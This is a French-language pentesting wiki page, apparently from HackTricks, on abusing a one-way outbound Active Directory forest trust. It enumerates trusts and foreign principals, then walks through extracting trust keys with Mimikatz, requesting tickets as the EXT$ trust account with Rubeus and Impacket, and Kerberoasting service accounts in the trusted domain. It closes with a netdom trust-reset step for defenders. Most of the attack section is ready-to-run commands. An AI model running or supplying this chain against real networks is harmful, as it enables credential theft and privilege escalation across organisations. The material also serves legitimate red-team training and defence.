# <span class="translation-source-anchor" id="domaine-de-forêt-externe---unidirectionnelle-sortante"></span><span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Domaine de forêt externe - Relation de confiance unidirectionnelle (sortante)

{{#include ../../banners/hacktricks-training.md}}

Dans ce scénario, **votre domaine** **confie** certains **privilèges** à des principaux provenant d’un **autre domaine ou d’une autre forêt**.

## <span class="translation-source-anchor" id="enumeration"></span>Énumération

### <span class="translation-source-anchor" id="outbound-trust"></span>Relation de confiance sortante

```bash
# Notice Outbound trust
Get-DomainTrust
SourceName      : root.local
TargetName      : ext.local
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM

# Lets find the current domain group giving permissions to the external domain
Get-DomainForeignGroupMember
GroupDomain             : root.local
GroupName               : External Users
GroupDistinguishedName  : CN=External Users,CN=Users,DC=DOMAIN,DC=LOCAL
MemberDomain            : root.io
MemberName              : S-1-5-21-1028541967-2937615241-1935644758-1115
MemberDistinguishedName : CN=S-1-5-21-1028541967-2937615241-1935644758-1115,CN=ForeignSecurityPrincipals,DC=DOMAIN,DC=LOCAL
## Note how the members aren't from the current domain (ConvertFrom-SID won't work)
```

Si vous disposez du module AD, examinez également directement le **Trusted Domain Object (TDO)**. Vous obtiendrez ainsi les données brutes de la relation d’approbation stockées dans LDAP, dont vous aurez besoin par la suite pour déterminer si la voie la plus simple est **l’abus des FSP/groupes** ou **l’abus du compte de relation d’approbation** :

```powershell
# Enumerate the TDO created for the foreign forest/domain
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -SearchBase "CN=System,$((Get-ADDomain).DistinguishedName)" -Properties trustDirection,trustType,trustAttributes,flatName,securityIdentifier,whenCreated,whenChanged |
  Select Name,flatName,trustDirection,trustType,trustAttributes,securityIdentifier,whenCreated,whenChanged

# Fast trust hygiene check from the outbound side
Get-ADTrust -Identity ext.local -Properties ForestTransitive,SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
```

Vous devriez également recenser les endroits où les principaux étrangers de `CN=ForeignSecurityPrincipals` se sont effectivement vu accorder des accès. Les gains fréquents sont les suivants :

- Des droits d’**administrateur local** sur un serveur/DC de votre domaine actuel
- L’appartenance à un **groupe de domaine personnalisé** disposant d’ACL sur des utilisateurs, des ordinateurs ou des GPO
- Des droits permettant de modifier des **objets ordinateur**, ce qui peut ensuite permettre une attaque [RBCD](resource-based-constrained-delegation.md) si la configuration de la relation d’approbation le permet

## <span class="translation-source-anchor" id="trust-account-attack"></span>Attaque contre le compte de relation d’approbation

Lorsqu’une relation d’approbation unidirectionnelle est créée depuis le domaine ou la forêt **B** vers le domaine ou la forêt **A** (**B fait confiance à A**), un **compte de relation d’approbation** pour **B** est créé dans **A**. Du point de vue de la relation d’approbation sortante de **A**, cela est utile, car si vous compromettez ensuite **B** (le côté qui accorde sa confiance), vous pouvez y extraire le secret de la relation d’approbation et vous authentifier auprès de **A** en tant que `B$`.<sup>[[1]](#references)</sup>

Le point essentiel à comprendre est que le mot de passe et les éléments Kerberos de ce compte de relation d’approbation peuvent être extraits d’un contrôleur de domaine du domaine **qui accorde sa confiance** à l’aide de :<sup>[[1]](#references)</sup>

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
```

Cela fonctionne parce que le compte d’approbation créé dans le domaine **approuvé** est un principal actif qui dispose des droits de base d’un utilisateur ordinaire de ce domaine. Ces droits suffisent souvent pour commencer à énumérer LDAP, demander des tickets et trouver la prochaine voie d’élévation des privilèges.<sup>[[1]](#references)</sup>

Dans un scénario où `ext.local` est le domaine **approuvant** et `root.local` le domaine **approuvé**, un compte utilisateur nommé `EXT$` est créé dans `root.local`. L’extraction des clés d’approbation depuis `ext.local` révèle des identifiants utilisables en tant que `root.local\EXT$` auprès de `root.local` :<sup>[[1]](#references)</sup>

```bash
lsadump::trust /patch
```

Ensuite, utilisez la clé **RC4** extraite pour vous authentifier en tant que `root.local\EXT$` au sein de `root.local` :<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /user:EXT$ /domain:root.local /rc4:<RC4> /dc:dc.root.local /ptt
```

Énumérez ensuite le domaine de confiance sous l’identité de ce principal, par exemple en effectuant un Kerberoasting sur un SPN de grande valeur dans `root.local` :<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe kerberoast /user:svc_sql /domain:root.local /dc:dc.root.local
```

### <span class="translation-source-anchor" id="from-linux"></span>Depuis Linux

Si vous avez récupéré la clé **RC4** du compte de confiance, la même méthode fonctionne depuis Linux avec Impacket :

```bash
python getTGT.py -dc-ip dc.root.local root.local/EXT\$ -hashes :<RC4>
export KRB5CCNAME=EXT\$.ccache

# Kerberoast from the trusted domain as the trust account
GetUserSPNs.py -request -k -no-pass -dc-ip dc.root.local root.local/EXT\$ -outputfile root_spns.kerberoast

# Or reduce noise and request only one user
GetUserSPNs.py -request-user svc_sql -k -no-pass -dc-ip dc.root.local root.local/EXT\$
```

Si **RC4** n’est pas accepté, revenez au **mot de passe en clair** récupéré (ou aux clés **AES** dérivées) et réutilisez, depuis ce point d’appui, les procédures habituelles d’[Over-Pass-the-Hash / Pass-the-Key](over-pass-the-hash-pass-the-key.md) et de [Kerberoast](kerberoast.md).

### <span class="translation-source-anchor" id="pièges-liés-au-matériel-de-clés"></span><span class="translation-source-anchor" id="key-material-gotchas"></span>Pièges liés aux clés

Ne confondez pas les **clés d’approbation** et les **identifiants du compte d’approbation** :<sup>[[1]](#references)</sup>

- Dans une approbation unidirectionnelle, les deux côtés stockent un **TDO**, mais le compte utilisateur **`EXT$` n’existe que dans le domaine approuvé**.
- Le mot de passe actuel du compte d’approbation est reflété dans le secret d’approbation du TDO (`NewPassword` / clé d’approbation actuelle).
- La clé d’approbation **RC4** est l’élément le plus facile à réutiliser avec `asktgt` en tant que compte d’approbation ; dans les configurations par défaut, c’est généralement l’enctype qui fonctionne, car le compte d’approbation a souvent un attribut `msDS-SupportedEncryptionTypes` vide.
- Si vous envisagez d’utiliser des **clés d’approbation AES**, n’oubliez pas qu’elles ne sont pas interchangeables avec les clés AES du compte d’approbation, car leurs sels diffèrent.

Pour la technique présentée sur cette page, privilégiez donc soit les données **RC4** extraites, soit le mot de passe **en clair** récupéré.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="récupération-du-mot-de-passe-du-trust-en-clair"></span><span class="translation-source-anchor" id="gathering-cleartext-trust-password"></span>Obtention du mot de passe d’approbation en clair

Dans la procédure précédente, le hash d’approbation a été utilisé à la place du **mot de passe en clair** (qui est également **extrait par mimikatz**).<sup>[[1]](#references)</sup>

Le mot de passe en clair peut être obtenu en convertissant la sortie \[ CLEAR ] de mimikatz depuis l’hexadécimal, puis en supprimant les octets nuls `\x00` :<sup>[[1]](#references)</sup>

![Attaque du compte d’approbation - Obtention du mot de passe d’approbation en clair : le mot de passe en clair peut être obtenu en convertissant la sortie ( CLEAR ) de mimikatz depuis l’hexadécimal et en supprimant les octets nuls...](<../../images/image (938).png>)

Lors de la création d’une relation d’approbation, il arrive que l’utilisateur doive saisir un mot de passe pour cette approbation. Dans cette démonstration, la clé correspond au mot de passe d’approbation d’origine et est donc lisible par un humain. Lorsque la clé est renouvelée (par défaut : tous les 30 jours), le mot de passe en clair cesse généralement d’être lisible par un humain, mais reste techniquement utilisable.<sup>[[1]](#references)</sup>

Le mot de passe en clair peut servir à s’authentifier normalement avec le compte d’approbation, au lieu de demander un TGT avec la clé secrète Kerberos de ce compte. Ici, une requête est effectuée depuis `ext.local` vers `root.local` pour obtenir les membres de `Domain Admins` :<sup>[[1]](#references)</sup>

![Attaque du compte d’approbation - Obtention du mot de passe d’approbation en clair : le mot de passe en clair peut servir à s’authentifier normalement avec le compte d’approbation, au lieu de demander un TGT...](<../../images/image (792).png>)

### <span class="translation-source-anchor" id="limitations-pratiques"></span><span class="translation-source-anchor" id="practical-limitations"></span>Limites pratiques

> [!WARNING]
> Les comptes d’approbation sont des principaux difficiles à utiliser. Les ouvertures de session interactives, telles que **RUNAS / console / RDP**, ne sont pas la voie prévue ici, et les tentatives d’authentification **NTLM** peuvent échouer avec `STATUS_NOLOGON_INTERDOMAIN_TRUST_ACCOUNT`. Prévoyez plutôt des **ouvertures de session réseau Kerberos** (`asktgt`, LDAP, CIFS, Kerberoast).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="note-sur-la-persistance--le-nettoyage"></span><span class="translation-source-anchor" id="persistence--cleanup-note"></span>Remarque sur la persistance et le nettoyage

Si les défenseurs constatent que le domaine qui accorde l’approbation a été compromis, ils doivent renouveler le secret d’approbation des **deux côtés** avec `netdom trust ... /resetOneSide ...`. Pour un opérateur, c’est important, car une **réinitialisation manuelle invalide immédiatement les anciennes données d’approbation**, tandis que le renouvellement normal du mot de passe d’approbation conserve les valeurs actuelle et précédente pendant la transition.<sup>[[2]](#references)</sup>

```bash
# Run once from the trusted side
netdom trust root.local /domain:ext.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*

# Run once from the trusting side
netdom trust ext.local /domain:root.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*
```

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Le filtrage des SID comme frontière de sécurité entre domaines ? (Partie 7) – Attaque du compte d’approbation – du domaine approuvant au domaine approuvé](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-7)
- [2] [Récupération d’une forêt AD – Réinitialisation du mot de passe d’une relation d’approbation](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-trust)

{{#include ../../banners/hacktricks-training.md}}
